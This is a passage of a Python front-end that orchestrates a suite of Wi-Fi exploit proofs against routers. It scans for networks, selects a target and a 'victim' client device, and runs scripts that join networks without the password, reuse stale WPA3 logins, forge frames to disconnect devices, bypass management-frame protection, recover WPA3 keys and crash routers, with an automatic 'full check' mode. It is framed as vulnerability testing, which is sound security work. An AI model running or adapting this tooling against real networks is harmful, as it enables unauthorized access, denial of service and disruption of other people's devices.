    original channel (`skip`) at the end, so "s" (listen 10 s longer) still listens where it
    started. Returns the updated sorted (bssid, net) list.
    """
    chans = [c for c in (SUPPORTED_CHANNELS or SWEEP_CHANNELS) if c != skip]
    if not chans: return nets
    print('\nQuick scan of the remaining channels so both bands of a dual-band router show up ...')
    nets, failed, pulled = channel_pass(sn, iface, nets, chans,
                                        (lambda ch: 1.5 if ch <= 14 else 0.8), 'quick')
    if skip is not None: set_channel(iface, skip, quiet=True)      # back to the starting channel
    _report_scan_problems(failed, pulled)
    with sn.lock: total = len(sn.nets); nets = sorted(sn.nets.items(), key=lambda kv: -kv[1]['n'])
    print('  quick scan done — %d network(s) heard in total.' % total)
    return nets


def slow_2ghz_pass(sn, iface, nets):
    """Slower, stubborn pass over channels 1-13 (2.5 s each, one retry per channel).

    Runs when the quick pass heard only 5 GHz networks although the adapter has a 5 GHz radio:
    some adapters deliver the first beacon on a retuned channel only after a long settle time,
    and 0.8-1.5 s is then too short — the 2.4 GHz side of a dual-band router never appears. If
    even this pass hears nothing on 1-13, the likely causes are printed for the user.
    """
    print('\nNo 2.4 GHz network heard yet — slower pass over channels 1-13 (2.5 s each) ...')
    nets, failed, pulled = channel_pass(sn, iface, nets, list(range(1, 14)), 2.5, '2.4 GHz', retry=True)
    _report_scan_problems(failed, pulled)
    if not any((n.get('ch') or 99) <= 14 for _b, n in nets):
        diagnose_no_2ghz(iface)
    return nets


def diagnose_no_2ghz(iface):
    """Print the likely causes when no 2.4 GHz network is heard on channels 1-13 at all."""
    print('\n  Still no 2.4 GHz network heard on channels 1-13. Likely causes:')
    print('   1. Another program still controls the radio and keeps pulling it to another channel\n'
          '      (see the WARNING above, if one was printed).')
    print('   2. The router\'s 2.4 GHz radio is switched off (check the router\'s web page), or its\n'
          '      network name is hidden.')
    print('   3. The 2.4 GHz signal is too weak for this adapter right now.')
    print('  Check by hand (a beacon line every ~0.1 s means 2.4 GHz is fine here):')
    print('    sudo iw dev %s set channel 6' % iface)
    print('    sudo tcpdump -i %s -n -c 10 type mgt' % iface)


def find_beacons(sn, iface, scan_time, sweep=True):
    """Listen on the current channel, then a fast pass over every other supported channel.

    Both bands of a dual-band router appear in the first network list even when the adapter was
    parked on the 5 GHz channel. Returns the sorted list of (bssid, net) tuples. Networks found on
    each channel accumulate in sn.nets, so after the pass the list contains every network heard on
    every channel tried. If nothing is heard at all, the full 1.5 s sweep runs instead.
    """
    info = iw_info(iface) or {}
    ch = info.get('channel')
    print('Listening for beacons for %.1f s (channel %s) ...' % (scan_time, ch if ch is not None else '?'))
    time.sleep(scan_time)
    if sn.dead: sys.exit('capture died (tcpdump exited early). Is the interface still in monitor mode?')
    with sn.lock: nets = sorted(sn.nets.items(), key=lambda kv: -kv[1]['n'])
    if nets:
        # Heard something on the parked channel. Now the fast pass over every other channel so
        # the first list covers both bands (the parked channel is usually the 5 GHz one the
        # adapter was associated with; the 2.4 GHz network would never appear otherwise).
        nets = quick_pass(sn, iface, nets, skip=ch)
        # One gap left: a dual-band router whose 2.4 GHz side was still not heard (slow retune
        # settle). Look harder before offering the list — that side is the one users keep
        # reporting as "never scanned".
        if nets and max(SUPPORTED_CHANNELS or SWEEP_CHANNELS) > 14 and \
                all((n.get('ch') or 0) > 14 for _b, n in nets):
            nets = slow_2ghz_pass(sn, iface, nets)
        return nets
    # Nothing on the current channel. Sweep all channels the adapter supports.
    print('\nNo beacons on channel %s.' % (ch if ch is not None else '?'))
    if sweep: return sweep_channels(sn, iface, nets, skip=ch)
    return nets


def diagnose_no_monitor_iface():
    """Print helpful info when no monitor-mode interface is found at all.

    Lists every wireless interface on the system with its current mode and channel, then prints the
    exact fix commands for each managed-mode interface. The recurring failure mode here is: user puts
    a USB adapter into monitor mode, NetworkManager resets it to managed within seconds, run.py reports
    "no monitor-mode interface found" with only a generic hint. Now it names the interface and the fix.
    """
    wlans = list_wireless_ifaces()
    if not wlans:
        print('  No wireless interfaces detected at all. Is your USB Wi-Fi adapter plugged in and recognised?')
        print('  Check:  lsusb  ;  dmesg | tail -20  ;  iw dev')
        return
    print('  Wireless interfaces present, but none in monitor mode:')
    managed = []
    for iface in wlans:
        info = iw_info(iface) or {}
        t = info.get('type', '?')
        ch = info.get('channel', '?')
        print('    %-22s type=%-10s channel=%s' % (iface, t, ch))
        if t != 'monitor':
            managed.append(iface)
    if not managed:
        print('\n  All wireless interfaces are already in monitor mode, but /sys/class/net/*/type did not report 803.\n'
              '  This is unexpected; check:  iw dev')
        return
    print('\n  To put a managed interface into monitor mode AND stop NetworkManager grabbing it back:')
    for iface in managed:
        print('    sudo nmcli dev set %s managed no' % iface)
        print('    sudo ip link set %s down && sudo iw dev %s set type monitor && sudo ip link set %s up' % (iface, iface, iface))
        print('    sudo iw dev %s set channel <channel of the AP>' % iface)
        print()
    print('  Or for a one-shot session kill (stops NetworkManager / wpa_supplicant / avahi for this session):')
    print('    sudo airmon-ng check kill      (or: sudo systemctl stop NetworkManager)')


# --- Plain-English verdicts ----------------------------------------------------------------
# Each proof ends with a technical RESULT line. These rules translate it into one sentence the
# user can act on, plus a tag for the automatic full check's report. Order matters: the first
# matching needle wins, so the strongest signal goes first. run() prints the sentence after every
# proof — this is the verification step the original writeup left to the user ("grep the router"),
# internalised: nothing is left to check by hand.
TAG_PROBLEM = 'PROBLEM FOUND'
TAG_SAFE = 'resisted'
TAG_UNKNOWN = 'could not tell'
TAG_SKIP = 'skipped'

VERDICT_RULES = {
    '01_wps_ie_assoc_bypass.py': (
        ('RESULT: VERIFIED over the air', TAG_PROBLEM,
         'WHAT THIS MEANS: VULNERABLE — the router answered unencrypted data from a device that never\n'
         '  logged in. Anyone nearby could do the same.'),
        ('RESULT: affected pattern', TAG_PROBLEM,
         'WHAT THIS MEANS: VULNERABLE — the router let a device join without the password when a WPS\n'
         '  tag was attached to the join request.'),
        ('RESULT: inconclusive', TAG_UNKNOWN,
         'WHAT THIS MEANS: cannot tell yet — this router also accepts completely empty join requests,\n'
         '  so this test alone proves nothing. Try test 2 or test 4.'),
        ('RESULT: not reproduced', TAG_SAFE,
         'WHAT THIS MEANS: the router resisted this attack — no password-free join was accepted.'),
    ),
    '02_zero_pmk_wps_path.py': (
        ('handshake COMPLETED with PMK = 0^32', TAG_PROBLEM,
         'WHAT THIS MEANS: VULNERABLE — the router gave the script a full connection (IP address and\n'
         '  all) without the password.'),
        ('RESULT: not completed', TAG_SAFE,
         'WHAT THIS MEANS: the router resisted this attack — the password-free connection did not\n'
         '  complete.'),
    ),
    '03_stale_sae_zero_pmk.py': (
        ('completed its side of the handshake with PMK = 0^32', TAG_PROBLEM,
         'WHAT THIS MEANS: VULNERABLE — the router accepted a connection in the name of a device that\n'
         '  had already left, without the password.'),
        ('RESULT: association refused', TAG_UNKNOWN,
         'WHAT THIS MEANS: cannot tell yet — this is NOT "the router is safe". At the moment of the\n'
         '  test the router simply had no reusable WPA3 login for that device. On a mixed\n'
         '  WPA2/WPA3 network phones often log in via WPA2, which leaves nothing to reuse. Re-run\n'
         '  the test right after the device logs in (its Wi-Fi details showing "WPA3"); a\n'
         '  vulnerable router would then be accepted.'),
        ('RESULT: no message 3; message 2 was not accepted', TAG_SAFE,
         'WHAT THIS MEANS: the router resisted this attack — it rejected the password-free handshake.'),
        ('association accepted but no message 1', TAG_UNKNOWN,
         'WHAT THIS MEANS: cannot tell yet — the router accepted the join but never sent the handshake\n'
         '  step the script needs.'),
    ),
    '04_preauth_plaintext_data.py': (
        ('RESULT: VERIFIED over the air', TAG_PROBLEM,
         'WHAT THIS MEANS: VULNERABLE — the router accepted and answered unencrypted data before the\n'
         '  login check finished.'),
        ('RESULT: not confirmed over the air', TAG_UNKNOWN,
         'WHAT THIS MEANS: cannot tell yet — no answer was heard on the air, and some routers accept\n'
         '  silently. This is not a clean pass.'),
    ),
    '05_owe_null_deref_crash.py': (
        ('beacons STOPPED', TAG_PROBLEM,
         'WHAT THIS MEANS: VULNERABLE — the router CRASHED and is rebooting (expect it back in 1–2\n'
         '  minutes; everyone on it was disconnected).'),
        ('access point still beaconing', TAG_SAFE,
         'WHAT THIS MEANS: the router resisted this attack — it stayed up.'),
    ),
    '06_msg4_null_deref_crash.py': (
        ('beacons STOPPED', TAG_PROBLEM,
         'WHAT THIS MEANS: VULNERABLE — the router CRASHED and is rebooting (expect it back in 1–2\n'
         '  minutes; everyone on it was disconnected).'),
        ('access point still beaconing', TAG_SAFE,
         'WHAT THIS MEANS: the router resisted this attack — it stayed up.'),
    ),
    '07_auth_frame_client_removal.py': (
        ('now treats the victim as not authenticated', TAG_PROBLEM,
         'WHAT THIS MEANS: VULNERABLE — one fake message was enough to kick the device off the Wi-Fi.'),
        ('no deauthentication towards the victim', TAG_SAFE,
         'WHAT THIS MEANS: the router resisted this attack — the fake message had no effect on it.'),
    ),
    '08_four_address_client_removal.py': (
        ('now treats the victim as not authenticated', TAG_PROBLEM,
         'WHAT THIS MEANS: VULNERABLE — one fake message was enough to kick the device off the Wi-Fi.'),
        ('no deauthentication towards the victim', TAG_SAFE,
         'WHAT THIS MEANS: the router resisted this attack — the fake message had no effect on it.'),
    ),
    '09_pmf_category_bit.py': (
        ('PMF bypassed', TAG_PROBLEM,
         'WHAT THIS MEANS: VULNERABLE — the router answered a fake "protected" message, bypassing the\n'
         '  protection.'),
        ('RESULT: inconclusive', TAG_UNKNOWN,
         'WHAT THIS MEANS: cannot tell yet — the control request also got answers, so the victim may\n'
         '  not be using WPA3/PMF. Retry with a WPA3-connected phone.'),
        ('RESULT: not reproduced', TAG_SAFE,
         'WHAT THIS MEANS: the router resisted this attack — it ignored the fake protected message.'),
    ),
    'sae_state_search.py': (
        ('RESULT: no register state matches', TAG_SAFE,
         'WHAT THIS MEANS: the router resisted this attack — the WPA3 secret key could not be\n'
         '  recovered from the captured login.'),
        ('matching state(s)', TAG_PROBLEM,
         'WHAT THIS MEANS: VULNERABLE — the WPA3 secret key was recovered from the captured login,\n'
         '  without the password.'),
    ),
}


def plain_verdict(script, out):
    """Translate a proof's output into (tag, plain-English sentence), or None if unrecognized.

    None is returned when the proof printed no RESULT line (dry-run, early exit, crash), so the
    caller prints nothing instead of guessing.
    """
    rules = VERDICT_RULES.get(os.path.basename(script))
    if not rules or 'Traceback' in out: return None
    for needle, tag, text in rules:
        if needle in out: return tag, text
    return None


def run(script, args, common, on_interrupt='raise'):
    """Run a proof, show its output live, and add a plain-English verdict at the end.

    The verdict translates the proof's technical RESULT line into one sentence (the verification
    step the original writeup left to the user). Returns (returncode, output) so the automatic
    full check can record each outcome.

    on_interrupt='raise' (the default) lets a Ctrl-C abort the whole front-end once the proof has
    had a few seconds to print its own exit summary — the automatic full check relies on that.
    on_interrupt='return' (the stoppable attacks: the crash-router proofs) instead comes back to
    the menu: Ctrl-C reaches the proof too (same terminal process group), its summary is drained
    and shown, and the front-end carries on.
    """
    cmd = [sys.executable, os.path.join(HERE, script)] + common + args
    print('\n$ ' + ' '.join(cmd) + '\n'); sys.stdout.flush()
    p = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
    chunks = []
    interrupted = False
    try:
        for line in p.stdout:
            chunks.append(line); sys.stdout.write(line)
    except KeyboardInterrupt:
        # The proof got the same Ctrl-C (same terminal process group) and exits on its own,
        # printing its exit summary as it goes. Keep reading the pipe — bounded, from a daemon
        # thread — so that summary is not lost: a child writing into a pipe whose read end closed
        # dies with a BrokenPipeError traceback instead of the clean summary.
        interrupted = True
        print('\n(Ctrl-C — waiting a few seconds for the proof to finish up ...)')
        rest = []
        def _drain():
            try:
                for line in p.stdout: rest.append(line)
            except (OSError, ValueError): pass
        t = threading.Thread(target=_drain, daemon=True)
        t.start(); t.join(6.0)
        for line in rest: chunks.append(line); sys.stdout.write(line)
    finally:
        p.stdout.close()
        rc = _reap(p)
    out = ''.join(chunks)
    v = plain_verdict(script, out)
    if v: print('\n' + v[1])
    if interrupted:
        if on_interrupt == 'return':
            print('\n(attack stopped — back at the menu)')
            return rc, out
        raise KeyboardInterrupt          # abort the front-end, exactly as before
    return rc, out


def _reap(p, grace=3.0):
    """p.wait() with a watchdog: a proof that ignores Ctrl-C is killed after `grace` seconds."""
    box = []
    t = threading.Thread(target=lambda: box.append(p.wait()), daemon=True)
    t.start(); t.join(grace)
    if not box:
        try: p.kill()
        except OSError: pass
        box.append(p.wait())
    return box[0]


def capture_sae_login(tcpdump, iface, sn, bssid, ssid, timeout=120):
    """Record management frames until a WPA3 login of the selected network is seen; return the pcap path."""
    fd, path = tempfile.mkstemp(prefix='sae_login_', suffix='.pcap')
    os.close(fd)
    p = subprocess.Popen([tcpdump, '-i', iface, '--immediate-mode', '-U', '-w', path, 'type mgt'],
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    seen = False
    try:
        print('\nConnect a device to "%s" with the correct passphrase NOW. Waiting up to %d s for a WPA3 login ...' % (
            ssid, timeout))
        t0 = time.time()
        while time.time() - t0 < timeout:
            time.sleep(1)
            print('\r  waiting for the login ... %3d s left  ' % (timeout - int(time.time() - t0)), end='', flush=True)
            with sn.lock:
                seen = any(b == bssid and t > t0 and (bssid, s) in sn.sae
                           for (b, s), t in sn.assoc_ok.items())
            if seen: break
        print()
        if seen:
            time.sleep(3)          # let the AP's commit and the confirm frames reach the capture
        else:
            print('No WPA3 login seen.')
    finally:
        p.terminate()
        try: p.wait(timeout=5)
        except subprocess.TimeoutExpired: p.kill(); p.wait()
    if not seen:
        os.unlink(path)
        return None
    print('Captured the login to %s' % path)
    return path


def ensure_injector(path):
    """Use a current multi-frame injector, rebuilding/falling back to the bundled one when possible."""
    bundled = os.path.join(HERE, 'inject')
    source = os.path.join(HERE, 'inject.c')
    if injector_supports_batch(path): return path
    same = os.path.realpath(path) == os.path.realpath(bundled)
    if (same or not injector_supports_batch(bundled)) and os.path.isfile(source):
        print('The bundled injector is missing or stale; rebuilding it with multi-frame --frame support ...')
        mk = ['make', '-C', HERE, '-B']
        if not shutil.which('cc') and shutil.which('gcc'): mk.append('CC=gcc')   # make's CC defaults to plain cc
        try:
            r = subprocess.run(mk, capture_output=True, text=True)
        except OSError as e:
            sys.exit('could not run make to build %s: %s' % (bundled, e))
        if r.returncode != 0 or not injector_supports_batch(bundled):
            sys.exit('could not build %s:\n%s' % (bundled, (r.stdout + r.stderr).strip()))
    if same and injector_supports_batch(bundled): return bundled
    if injector_supports_batch(bundled):
        print('WARNING: %s is missing or has no multi-frame --frame support; using the bundled injector %s' % (
            path, bundled))
        return bundled
    if not os.path.exists(path):
        sys.exit('injector not found: %s\nBuild it first:  make -C %s' % (path, HERE))
    sys.exit('injector %s does not support multi-frame --frame injection. Rebuild it from the current '
             'inject.c, or use the bundled injector: %s' % (path, bundled))


def pick_net(nets, a):
    """Filter the heard networks by --bssid / --ssid, then auto-pick the strongest or prompt.

    `nets` is the sniffer's list of (bssid_bytes, net_dict) sorted by beacon count descending.
    Returns (bssid_bytes, net_dict, ssid_str), or None when --scan-only is set (just prints and
    returns). In the interactive picker the user can also answer 's' (return 'more': listen 10 s
    longer on the current channel) or 'a' (return 'sweep': sweep every supported channel) instead
    of accepting the first networks heard — the caller re-prompts with the accumulated list.
    Exits with a clear error when a filter matches nothing, or when --auto is set and a filter is
    ambiguous.
    """
    filtered = list(nets)
    if a.bssid:
        target = d.mac(a.bssid)
        filtered = [(b, n) for b, n in filtered if b == target]
        if not filtered:
            sys.exit('no beacon heard from --bssid %s on this channel (wrong channel, or NetworkManager '
                     'reset the interface?)' % a.bssid)
    if a.ssid is not None:
        filtered = [(b, n) for b, n in filtered if n['ssid'] == a.ssid]
        if not filtered:
            sys.exit('no beacon heard from --ssid %r on this channel (hidden SSIDs cannot be matched by name; '
                     'use --bssid instead)' % a.ssid)
    band = getattr(a, 'band', None)
    if band:
        want5 = band == '5'
        filtered = [(b, n) for b, n in filtered if ((n.get('ch') or 0) > 14) == want5]
        if not filtered:
            sys.exit('no %s GHz network heard in the scan (channels %s). Re-run without --band to see '
                     'every network' % (band, '36-165' if want5 else '1-13'))

    # Sort by how many tests apply (most first), then by live signal strength, then beacons heard.
    def _sigsort(n):
        s = n.get('sig')
        return s if s is not None else -1000      # unknown sorts last; 0 dBm must not (falsy!) sort last
    filtered = sorted(filtered, key=lambda kv: (-count_proofs(kv[1]), -_sigsort(kv[1]), -kv[1]['n']))
    rows = ['%s  %-26s ch %-3s %-8s %-24s%s%s  %d/10 tests' % (d.macs(b), (n['ssid'] or '(hidden)')[:26],
            n['ch'] or '?', fmt_sig(n.get('sig')), sec(n),
            '  WPS' if n['wps'] else '', '  MTK' if n['mtk'] else '', count_proofs(n)) for b, n in filtered]
    if a.scan_only:
        print('\nNetworks found:'); [print('  ' + r) for r in rows]; return None

    # Explicit filter or --auto: don't prompt unless the filter was ambiguous (multiple SSID matches, no --auto).
    if filtered and (a.bssid or a.ssid is not None or a.auto):
        if len(filtered) == 1 or a.auto or a.bssid:
            b, n = filtered[0]
            print('Selected: %s' % rows[0])
        else:
            # --ssid matched several BSSIDs (same SSID, different APs); still prompt.
            k = choose('Multiple networks match --ssid %r:' % a.ssid, rows)
            b, n = filtered[k]
    else:
        # Interactive picker: the list can be extended instead of accepting the first networks
        # heard. 's' listens 10 s longer on the current channel, 'a' sweeps every supported
        # channel (2.4 GHz + 5 GHz if the adapter has it); both re-enter with the networks
        # accumulated so far. 'q' quits.
        while True:
            print('\nNetworks heard so far (%d):' % len(filtered))
            for i, r in enumerate(rows, 1): print('  %2d  %s' % (i, r))
            if not filtered:
                print('  (nothing heard yet — try "a" to sweep all channels, or "s" to listen longer)')
            s = ask('number (s = listen 10 s longer, a = sweep all channels, q = quit)').strip().lower()
            if s == 's': return 'more'
            if s == 'a': return 'sweep'
            if s in ('q', 'quit'): sys.exit()
            if filtered and s.isdigit() and 1 <= int(s) <= len(filtered):
                b, n = filtered[int(s) - 1]
                break
    ssid = n['ssid'] or (a.ssid if a.ssid is not None else ask('SSID of the hidden network'))
    return b, n, ssid


def sae_candidates(sn, bssid):
    """Devices that logged into this network with WPA3 (SAE) while the script was watching.

    Returns a list of (mac_bytes, last_data_ts, assoc_ts), most recently heard first. Both kinds
    are included:
      - devices still connected (the best option-3 targets: the script kicks them off first,
        which is exactly what makes their login stale), and
      - devices that already went silent (their login is already stale).
    The option-3 picker always shows this list — one entry or many — so the user always sees what
    they are choosing from; the automatic full check takes the first (most recent) entry.
    """
    with sn.lock:
        out = [(s, sn.clients.get((b, s), 0), t) for (b, s), t in sn.assoc_ok.items()
               if b == bssid and (b, s) in sn.sae]
    out.sort(key=lambda x: -x[1])                      # most recently heard first
    return out


def pick_victim(sn, bssid, a, role='that is to be removed'):
    """Return a victim MAC address string for the client-removal / PMF proofs, or '' to cancel.

    Order: --victim on the command line, then a numbered list of active clients (with their IPs
    sniffed from ARP traffic) for the user to pick from, then a 5 s listen if none are heard yet.
    """
    if a.victim:
        try: d.mac(a.victim)
        except ValueError:
            print('bad --victim address: %s' % a.victim); return ''
        print('Using --victim %s (%s)' % (a.victim, role))
        return a.victim
    # Gather active clients, re-sorted by recency (smallest age = most recent).
    cl = sorted(sn.clients_of(bssid, within=60), key=lambda x: x[1])
    if not cl:
        print('\nNo active client heard yet. Listening for 5 s for client traffic ...')
        time.sleep(5)
        cl = sorted(sn.clients_of(bssid, within=60), key=lambda x: x[1])
    if not cl:
        print('No client traffic heard. Pass --victim <MAC> explicitly, or connect a device first.')
        return ''
    # Show a numbered list with MAC, IP (if known from ARP), and last-heard age.
    with sn.lock:
        rows = []
        for mac_bytes, age in cl:
            ip = sn.client_ips.get((bssid, mac_bytes), '?')
            rows.append('%s  IP=%-15s  last heard %.0f s ago' % (d.macs(mac_bytes), ip, age))
    i = choose('Active clients on this network (pick a victim, %s):' % role, rows, allow_none=True)
    if i is not None:
        return d.macs(cl[i][0])
    return ''        # no free-text fallback — return to the menu


def pick_proof3_target(sn, bssid, net, ssid):
    """Pick the device proof 3 will kick off (deauth) and connect as.

    Returns the MAC bytes, or the string 'wait' (wait up to 2 min for a WPA3 login), or None
    (back to the menu). One list, always shown, with every choice on it:
      - devices that logged into this network with WPA3 while the script was watching (the real
        targets of this proof: their login can be reused), and
      - every other device heard on the network, marked "no WPA3 login seen" — the router will
        most likely refuse those, but the user can pick one and deauth it anyway (that is the
        point: the deauth + impersonation attempt runs either way, no manual steps in between).
    """
    now = time.time()
    cands = sae_candidates(sn, bssid)
    known = {s for s, _last, _t in cands}
    others = [(mac, age) for mac, age in sn.clients_of(bssid, within=120) if mac not in known]
    others.sort(key=lambda x: x[1])                     # most recently heard first
    rows = []
    for s, last, t in cands:
        with sn.lock: ip = sn.client_ips.get((bssid, s), '?')
        state = ('connected now — the script will kick it off first' if now - last < 15
                 else 'silent for %.0f s — its login is already stale' % (now - last))
        rows.append('%s  IP=%-15s  WPA3 login %.0f s ago, %s' % (d.macs(s), ip, now - t, state))
    mixed = 2 in net['akms'] or 6 in net['akms']
    for mac, age in others:
        with sn.lock: ip = sn.client_ips.get((bssid, mac), '?')
        rows.append('%s  IP=%-15s  last heard %.0f s ago — no WPA3 login seen from it%s' % (
            d.macs(mac), ip, age,
            ' (mixed WPA2/WPA3: it probably used WPA2 — most likely refused, but you can try)'
            if mixed else ''))
    if rows:
        print('\nDevices on "%s" — pick which one to kick off (deauth) and connect as:' % ssid)
        for i, r in enumerate(rows, 1): print('  %2d  %s' % (i, r))
        if not cands:
            print('\n  (none of the above logged in with WPA3 while the script was watching — and for this\n'
                  '   proof that matters: only a WPA3 login can be reused. On a mixed WPA2/WPA3 network\n'
                  '   phones usually log in via WPA2. Pick a device anyway, or wait for a WPA3 login.)')
    else:
        print('\nNo device has been heard on "%s" at all yet (not even a non-WPA3 one). Connect one,\n'
              'or wait for a WPA3 login.' % ssid)
    while True:
        s = ask('number (w = wait up to 2 min for a WPA3 login, Enter = back to the menu)')
        if not s: return None
        if s == 'w': return 'wait'
        if s.isdigit() and 1 <= int(s) <= len(rows):
            return ([c[0] for c in cands] + [m for m, _ in others])[int(s) - 1]
        print('  enter a number from the list, w, or nothing.')


# --- Automatic full check (menu option 13 / --audit) --------------------------------------
# Order: safe tests first, the impersonation test in the middle (it kicks a device off), the
# kick-off tests after it (the device re-joins on its own in between), the crash tests last.
# Test 10 (SAE PMK recovery from a capture) is not part of the check: it needs a real WPA3 login
# to be captured on demand, which cannot be automated without someone connecting a device.


def ssid_base(ssid):
    """SSID with a dual-band suffix stripped: 'TP-Link_8E46_5G' -> 'TP-Link_8E46'."""
    s = (ssid or '').strip()
    for suf in ('_5GHz', '_5G', '_5ghz', '_5g'):
        if s.lower().endswith(suf.lower()): return s[:len(s) - len(suf)]
    return s


def router_bands(bssid, net, ssid, nets, band=None):
    """Every heard network that belongs to the same physical router as (bssid, net).

    Dual-band routers advertise one network per radio — typically 'TP-Link_8E46' on 2.4 GHz and
    'TP-Link_8E46_5G' on 5 GHz, with BSSIDs that differ only in the last byte. The automatic
    full check runs on every band of the router (not just the radio the adapter happened to be
    parked on) so the report covers the whole box. `band` ('2.4' / '5', from --band) keeps only
    that band. Returns a list of (bssid, net, ssid), 2.4 GHz band first — that is where most
    home devices are, and the client-based tests need connected devices.
    """
    out = [(bssid, net, ssid)]
    base = ssid_base(ssid)
    for b, n in nets:
        if b == bssid: continue
        same_name = bool(n['ssid']) and bool(base) and ssid_base(n['ssid']) == base
        same_box = b[:5] == bssid[:5]
        if not (same_name or same_box): continue
        if not n['ssid']:
            print('Note: %s looks like another radio of this router, but its name is hidden — it is not auto-tested.'
                  % d.macs(b))
            continue
        if band == '2.4' and (n.get('ch') or 0) > 14: continue
        if band == '5' and (n.get('ch') or 99) <= 14: continue
        out.append((b, n, n['ssid']))
    out.sort(key=lambda t: (t[1].get('ch') or 0) > 14)          # 2.4 GHz band first
    return out


def announce_bands(targets):
    """Tell the user the full check covers every radio of a dual-band router."""
    if len(targets) < 2: return
    print('\nThis router was heard on %d bands — the full check runs on each of them, so the report\n'
          'covers the whole router (not only the radio the scan started on):' % len(targets))
    for b, n, s in targets:
        print('  %s  "%s"  ch %-3s %s' % (d.macs(b), s, n.get('ch') or '?', sec(n)))

def audit_crash_flag(a):
    """Include the two reboot-the-router tests in an automatic full check?"""
    if a.yes_reboot: return True
    if a.auto or a.yes: return False          # scripted run without an explicit opt-in stays safe
    return confirm('Automatic full check: every test that applies to this network runs one after\n'
                   'another with no further questions, then a plain-English report says which\n'
                   'problems your router has.\n'
                   'Two of the tests CRASH the router (it reboots; everyone on it is disconnected\n'
                   'for a minute or two). Include those two crash tests?')


def wait_router_back(sn, bssid, timeout=180):
    """After a confirmed crash: wait until the AP's beacons arrive again (it rebooted)."""
    with sn.lock: before = sn.nets.get(bssid, {}).get('n', 0)
    print('\nWaiting for the router to finish rebooting (up to %d s) ...' % timeout)
    t0 = time.time()
    while time.time() - t0 < timeout:
        time.sleep(2)
        if sn.dead: break
        with sn.lock: n = sn.nets.get(bssid, {}).get('n', 0)
        if n > before:
            print('  the router is back up (beacons heard again).')
            return True
    print('  the router did not come back within %d s — check it by hand before testing again.' % timeout)
    return False


def run_audit(a, sn, targets, crash):
    """Run every applicable proof on every band of the router, then print a plain-English report.

    `targets` is one (bssid, net, ssid) per radio of the router — a dual-band router heard on
    both bands gets the full battery on each, so the report covers the whole box, not just the
    radio the adapter was parked on. Nothing is asked after this point: the victim is picked
    per band (the most recently active device; --victim overrides), LAN IPs are auto-detected,
    every proof's RESULT line is translated into a "WHAT THIS MEANS" verdict, and after a
    confirmed crash the check waits for the router to come back before continuing. The crash
    tests (05/06) run only when `crash` is true (--yes-reboot, or an explicit yes at the one
    crash question) and only once per router — the 2.4 GHz and 5 GHz radios reboot together.
    """
    results = []          # (band tag, test name, outcome tag, detail line)
    ips = a.lan_ips.split() if a.lan_ips else list(guess_lan_ips(sn))
    tcpdump = getattr(a, 'tcpdump', 'tcpdump')
    router_name = ssid_base(targets[0][2]) or targets[0][2]
    print('\n' + '=' * 72)
    print('AUTOMATIC FULL CHECK — router "%s"  (%d band(s) of this router heard)' % (router_name, len(targets)))
    print('=' * 72)
    print('LAN IPs for the data tests: %s / %s' % (ips[0], ips[1]))

    crash_done = set()    # crash tests already ran on another radio of this same router
    for idx, (bssid, net, ssid) in enumerate(targets):
        psk, sae = 2 in net['akms'] or 6 in net['akms'], 8 in net['akms']
        band_tag = '5GHz' if (net.get('ch') or 0) > 14 else '2.4GHz'
        common = ['--iface', a.iface, '--bssid', d.macs(bssid), '--inject', a.inject, '--tcpdump', tcpdump]
        if getattr(a, 'technical', False): common.append('--technical')
        if getattr(a, 'dry_run', False): common.append('--dry-run')
        wssid = ['--ssid', ssid]
        if net.get('ch'):
            print('\nSwitching the adapter to channel %d for the %s band ...' % (net['ch'], band_tag))
            set_channel(a.iface, net['ch'], quiet=True)
            time.sleep(1.5)          # let beacons and client traffic of this band arrive first
        print('\n' + '-' * 72)
        print('BAND %d of %d: "%s"  %s  ch %s  (%s)  — %s' % (
            idx + 1, len(targets), ssid, d.macs(bssid), net.get('ch') or '?', band_tag, sec(net)))
        print('-' * 72)
        # One victim for this band's kick-off tests: --victim, else the most recently active device.
        v = a.victim
        if not v:
            cl = sorted(sn.clients_of(bssid, within=90), key=lambda x: x[1])
            if not cl:
                print('No connected device heard on this band yet — listening 10 s for one ...')
                time.sleep(10)
                cl = sorted(sn.clients_of(bssid, within=90), key=lambda x: x[1])
            if cl: v = d.macs(cl[0][0])
        print('Device used for the kick-off tests: %s' % (
            v or 'none heard — those tests will be reported as "could not tell"'))

        def skip_reason(script):
            if script in ('05_owe_null_deref_crash.py', '06_msg4_null_deref_crash.py'):
                if not crash:
                    return 'the crash tests were not included (add --yes-reboot, or answer yes when asked)'
                if script in crash_done:
                    return 'already covered: it ran on this router\'s other radio (one box — both radios reboot together)'
            if script in ('02_zero_pmk_wps_path.py', '05_owe_null_deref_crash.py') and not (psk or sae):
                return 'this network is neither WPA2 nor WPA3'
            if script in ('04_preauth_plaintext_data.py', '06_msg4_null_deref_crash.py') and not psk:
                return 'needs WPA2'
            if script == '03_stale_sae_zero_pmk.py' and not sae:
                return 'needs WPA3'
            return 'not applicable on this network'

        tests = [
            ('01_wps_ie_assoc_bypass.py', 'join the network without the password (WPS trick)', True),
            ('02_zero_pmk_wps_path.py', 'get full internet access without the password', psk or sae),
            ('04_preauth_plaintext_data.py', 'accept data before the login check finishes', psk),
            ('09_pmf_category_bit.py', 'kick a device off with a fake "protected" message', True),
            ('03_stale_sae_zero_pmk.py', "reuse someone's WPA3 login after they've left", sae),
            ('07_auth_frame_client_removal.py', 'kick a device off with one fake message', True),
            ('08_four_address_client_removal.py', 'kick a device off by pretending to be the router', True),
            ('05_owe_null_deref_crash.py', 'CRASH the router — OWE method (it reboots)', psk or sae),
            ('06_msg4_null_deref_crash.py', 'CRASH the router — handshake method (it reboots)', psk),
        ]

        for script, name, applies in tests:
            if script in ('05_owe_null_deref_crash.py', '06_msg4_null_deref_crash.py') and \
                    (not crash or script in crash_done):
                applies = False              # crash tests: opt-in, and once per router, not per band
            if not applies:
                results.append((band_tag, name, TAG_SKIP, skip_reason(script)))
                continue
            if script in ('07_auth_frame_client_removal.py', '08_four_address_client_removal.py',
                          '09_pmf_category_bit.py') and not v:
                results.append((band_tag, name, TAG_UNKNOWN,
                                'no connected device to use as the victim — connect a phone and re-run'))
                continue
            if script == '01_wps_ie_assoc_bypass.py':
                args = wssid + ['--arp'] + ips
            elif script == '02_zero_pmk_wps_path.py':
                # No --hold here: during the check the proof must finish on its own.
                args = wssid + ['--arp'] + ips + ['--clock-timeout', '15', '--dhcp-hostname', DHCP_HOSTNAME]
